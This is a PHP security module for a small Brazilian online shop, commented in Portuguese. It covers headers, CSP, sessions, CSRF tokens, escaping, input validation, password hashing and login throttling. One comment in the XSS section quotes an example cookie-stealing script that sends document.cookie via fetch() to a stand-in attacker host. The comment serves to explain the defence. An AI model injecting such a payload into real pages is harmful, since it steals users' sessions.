<?php
declare(strict_types=1);

/* ============================================================
   SEGURANÇA — Ateliê Celeste

   Um arquivo só com as defesas, para não ficarem espalhadas e
   para ninguém esquecer de aplicar uma delas numa tela nova.

   Cada bloco aqui fecha UM tipo de ataque. Nenhum fecha todos.
   É por isso que se chama "defesa em camadas".
   ============================================================ */

require_once __DIR__ . '/db.php';


/* ============================================================
   1. CABEÇALHOS DE PROTEÇÃO
   Instruções que o navegador do visitante passa a obedecer.
   ============================================================ */
function enviar_cabecalhos_seguranca(): void
{
    if (headers_sent()) {
        return;
    }

    // Impede o navegador de "adivinhar" o tipo do arquivo.
    // Sem isso, um .txt com código dentro pode ser executado como script.
    header('X-Content-Type-Options: nosniff');

    // Proíbe o site de ser carregado dentro de um <iframe> de terceiros.
    // Fecha o clickjacking: um site falso põe o seu por cima com
    // opacidade zero e o visitante clica em "Comprar" sem saber.
    header('X-Frame-Options: DENY');

    // Quanto do endereço vaza quando o visitante clica num link externo.
    header('Referrer-Policy: strict-origin-when-cross-origin');

    // Desliga recursos que a loja não usa.
    header('Permissions-Policy: geolocation=(), microphone=(), camera=(), payment=()');

    // CSP: lista do que a página pode carregar. É a defesa mais forte
    // contra XSS — mesmo que um script estranho entre no HTML, o
    // navegador se recusa a executá-lo se a origem não estiver aqui.
    //
    // ATENÇÃO para a Fase 4: "script-src 'self'" bloqueia TAMBÉM os
    // atributos inline do HTML atual, como onerror="this.remove()"
    // e onload="...". Isso é proposital — atributo inline é
    // exatamente o vetor que o CSP existe para fechar.
    //
    // A migração correta é mover esses handlers para o app.js
    // (addEventListener), NÃO acrescentar 'unsafe-inline' aqui.
    // 'unsafe-inline' em script-src anula a proteção inteira.
    $csp = implode('; ', [
        "default-src 'self'",
        "script-src 'self'",
        "style-src 'self' https://fonts.googleapis.com 'unsafe-inline'",
        "font-src 'self' https://fonts.gstatic.com",
        "img-src 'self' data:",
        "connect-src 'self'",
        "form-action 'self' https://www.mercadopago.com.br https://www.mercadopago.com",
        "frame-ancestors 'none'",
        "base-uri 'self'",
    ]);
    header('Content-Security-Policy: ' . $csp);

    // Esconde a versão do PHP, que diria ao atacante quais falhas tentar.
    header_remove('X-Powered-By');
}


/* ============================================================
   2. SESSÃO
   ============================================================ */
function iniciar_sessao(): void
{
    if (session_status() === PHP_SESSION_ACTIVE) {
        return;
    }

    $https = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off')
          || (($_SERVER['HTTP_X_FORWARDED_PROTO'] ?? '') === 'https');

    session_set_cookie_params([
        'lifetime' => 0,          // morre ao fechar o navegador
        'path'     => '/',
        'secure'   => $https,     // só trafega em HTTPS
        'httponly' => true,       // JavaScript NÃO consegue ler o cookie.
                                  // Sem isso, um XSS rouba a sessão do admin.
        'samesite' => 'Lax',      // o cookie não é enviado em requisição
                                  // vinda de outro site: freia CSRF.
    ]);

    session_name('CELESTESESS');  // nome padrão PHPSESSID entrega a tecnologia
    session_start();

    // Expiração por inatividade
    $limite = (int) config('seguranca.sessao_expira');
    if (isset($_SESSION['visto_em']) && (time() - $_SESSION['visto_em']) > $limite) {
        encerrar_sessao();
        session_start();
    }
    $_SESSION['visto_em'] = time();
}

function encerrar_sessao(): void
{
    $_SESSION = [];

    if (ini_get('session.use_cookies')) {
        $p = session_get_cookie_params();
        setcookie(session_name(), '', time() - 42000,
            $p['path'], $p['domain'], $p['secure'], $p['httponly']);
    }

    session_destroy();
}


/* ============================================================
   3. CSRF — Cross-Site Request Forgery

   O ataque: a admin está logada. Ela abre outra aba com um site
   qualquer, que tem um formulário escondido apontando para
   /admin/produto-excluir.php. O navegador envia o cookie de
   sessão dela junto, e o produto some.

   A defesa: cada formulário carrega um token secreto que só
   existe na sessão. O site atacante não tem como adivinhá-lo.
   ============================================================ */
function csrf_token(): string
{
    iniciar_sessao();

    if (empty($_SESSION['csrf'])) {
        // random_bytes é criptograficamente seguro.
        // rand() e mt_rand() são previsíveis — nunca para segurança.
        $_SESSION['csrf'] = bin2hex(random_bytes(32));
    }

    return $_SESSION['csrf'];
}

/** Campo pronto para colar dentro de qualquer <form>. */
function csrf_campo(): string
{
    return '<input type="hidden" name="_csrf" value="' . e(csrf_token()) . '">';
}

function csrf_valido(?string $enviado): bool
{
    iniciar_sessao();

    if (empty($_SESSION['csrf']) || empty($enviado)) {
        return false;
    }

    // hash_equals compara em tempo CONSTANTE.
    // Um "===" comum para na primeira letra diferente, e a diferença
    // de microssegundos permite descobrir o token letra por letra.
    return hash_equals($_SESSION['csrf'], $enviado);
}

/** Barra a requisição se o token não bater. Use no topo de todo POST. */
function exigir_csrf(): void
{
    if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
        return;
    }

    if (!csrf_valido($_POST['_csrf'] ?? null)) {
        registrar_erro('CSRF inválido em ' . ($_SERVER['REQUEST_URI'] ?? '?'));
        http_response_code(419);
        exit('Sessão expirada. Recarregue a página e tente de novo.');
    }
}


/* ============================================================
   4. SAÍDA SEGURA — contra XSS

   Regra sem exceção: todo dado que veio do banco ou do visitante
   passa por e() antes de virar HTML.

   Sem isso, alguém cadastra um produto chamado
   <script>fetch('http://site-do-atacante/'+document.cookie)</script>
   e o script roda no navegador de quem abrir a loja.
   ============================================================ */
function e(?string $texto): string
{
    return htmlspecialchars($texto ?? '', ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}


/* ============================================================
   5. ENTRADA — validação e limpeza
   ============================================================ */
function entrada_texto(string $campo, int $max = 255, string $origem = 'POST'): string
{
    $bruto = $origem === 'GET' ? ($_GET[$campo] ?? '') : ($_POST[$campo] ?? '');

    if (!is_string($bruto)) {
        return '';
    }

    // Remove caracteres de controle invisíveis, que servem para
    // enganar validação e logs.
    $limpo = preg_replace('/[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]/u', '', $bruto);

    return mb_substr(trim($limpo), 0, $max, 'UTF-8');
}

function entrada_inteiro(string $campo, int $min = 0, int $max = PHP_INT_MAX): ?int
{
    $bruto = $_POST[$campo] ?? $_GET[$campo] ?? null;

    $n = filter_var($bruto, FILTER_VALIDATE_INT, [
        'options' => ['min_range' => $min, 'max_range' => $max],
    ]);

    return $n === false ? null : $n;
}

function entrada_email(string $campo = 'email'): ?string
{
    $bruto = mb_strtolower(trim((string) ($_POST[$campo] ?? '')));
    $ok = filter_var($bruto, FILTER_VALIDATE_EMAIL);

    return $ok === false ? null : mb_substr($ok, 0, 190);
}

/** "R$ 89,90", "89.90" e "8990" viram centavos: 8990. */
function entrada_preco_centavos(string $campo): ?int
{
    $bruto = (string) ($_POST[$campo] ?? '');
    $bruto = preg_replace('/[^\d,\.]/', '', $bruto);

    if ($bruto === '') {
        return null;
    }

    // Padrão brasileiro: ponto é milhar, vírgula é decimal.
    $bruto = str_replace('.', '', $bruto);
    $bruto = str_replace(',', '.', $bruto);

    if (!is_numeric($bruto)) {
        return null;
    }

    // round antes de (int): (int)(0.29 * 100) dá 28 por causa do float.
    return (int) round(((float) $bruto) * 100);
}


/* ============================================================
   6. SENHAS
   ============================================================ */
function criar_hash_senha(string $senha): string
{
    // PASSWORD_DEFAULT acompanha o que o PHP considera mais forte hoje
    // e muda sozinho nas versões futuras. O hash guarda o algoritmo
    // usado dentro dele, então senhas antigas continuam validando.
    return password_hash($senha, PASSWORD_DEFAULT);
}

function senha_confere(string $senha, string $hash): bool
{
    return password_verify($senha, $hash);
}

/** Recusa senhas fracas no cadastro do admin. */
function senha_e_forte(string $senha, ?string &$erro = null): bool
{
    if (mb_strlen($senha) < 10) {
        $erro = 'A senha precisa de pelo menos 10 caracteres.';
        return false;
    }
    if (!preg_match('/[a-zà-ú]/u', $senha) || !preg_match('/[A-ZÀ-Ú]/u', $senha)) {
        $erro = 'Use letras maiúsculas e minúsculas.';
        return false;
    }
    if (!preg_match('/\d/', $senha)) {
        $erro = 'Inclua pelo menos um número.';
        return false;
    }

    return true;
}


/* ============================================================
   7. FREIO CONTRA FORÇA BRUTA

   Sem isso, um script testa milhares de senhas por minuto.
   Contamos as falhas recentes por e-mail E por IP: a primeira
   protege a conta, a segunda protege contra varredura.
   ============================================================ */
function ip_binario(): string
{
    $ip = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
    $bin = @inet_pton($ip);

    return $bin === false ? inet_pton('0.0.0.0') : $bin;
}

function registrar_tentativa_login(string $email, bool $sucesso): void
{
    executar(
        'INSERT INTO login_tentativas (email, ip, sucesso) VALUES (?, ?, ?)',
        [mb_substr($email, 0, 190), ip_binario(), $sucesso ? 1 : 0]
    );
}

function login_bloqueado(string $email): bool
{
    $max    = (int) config('seguranca.max_tentativas_login');
    $janela = (int) config('seguranca.janela_tentativas');

    $linha = buscar_um(
        'SELECT COUNT(*) AS n
           FROM login_tentativas
          WHERE sucesso = 0
            AND criado_em > (NOW() - INTERVAL ? SECOND)
            AND (email = ? OR ip = ?)',
        [$janela, mb_substr($email, 0, 190), ip_binario()]
    );

    return ((int) ($linha['n'] ?? 0)) >= $max;
}

/** Limpeza do histórico antigo. Chame de vez em quando. */
function limpar_tentativas_antigas(): void
{
    executar('DELETE FROM login_tentativas WHERE criado_em < (NOW() - INTERVAL 7 DAY)');
}


/* ============================================================
   8. CONTROLE DE ACESSO DO PAINEL
   ============================================================ */
function usuario_logado(): ?array
{
    iniciar_sessao();

    if (empty($_SESSION['usuario_id'])) {
        return null;
    }

    return [
        'id'    => (int) $_SESSION['usuario_id'],
        'nome'  => (string) ($_SESSION['usuario_nome'] ?? ''),
        'email' => (string) ($_SESSION['usuario_email'] ?? ''),
    ];
}

function exigir_login(): array
{
    $usuario = usuario_logado();

    if ($usuario === null) {
        header('Location: /admin/entrar.php');
        exit;
    }

    return $usuario;
}


/* ============================================================
   9. RESPOSTA JSON (para a api/)
   ============================================================ */
function json_resposta(array $dados, int $codigo = 200): never
{
    enviar_cabecalhos_seguranca();
    http_response_code($codigo);
    header('Content-Type: application/json; charset=utf-8');

    echo json_encode($dados, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

function json_erro(string $mensagem, int $codigo = 400): never
{
    json_resposta(['ok' => false, 'erro' => $mensagem], $codigo);
}


/* ============================================================
   10. ARRANQUE
   Chame iniciar_app() na primeira linha de todo arquivo público.
   ============================================================ */
function iniciar_app(): void
{
    $cfg = config();

    date_default_timezone_set($cfg['site']['fuso'] ?? 'America/Sao_Paulo');
    mb_internal_encoding('UTF-8');

    if (($cfg['ambiente'] ?? 'prod') === 'dev') {
        ini_set('display_errors', '1');
        error_reporting(E_ALL);
    } else {
        // Em produção o visitante nunca vê um erro de PHP.
        ini_set('display_errors', '0');
        ini_set('log_errors', '1');
        ini_set('error_log', __DIR__ . '/erros.log');
        error_reporting(E_ALL);
    }

    enviar_cabecalhos_seguranca();
}
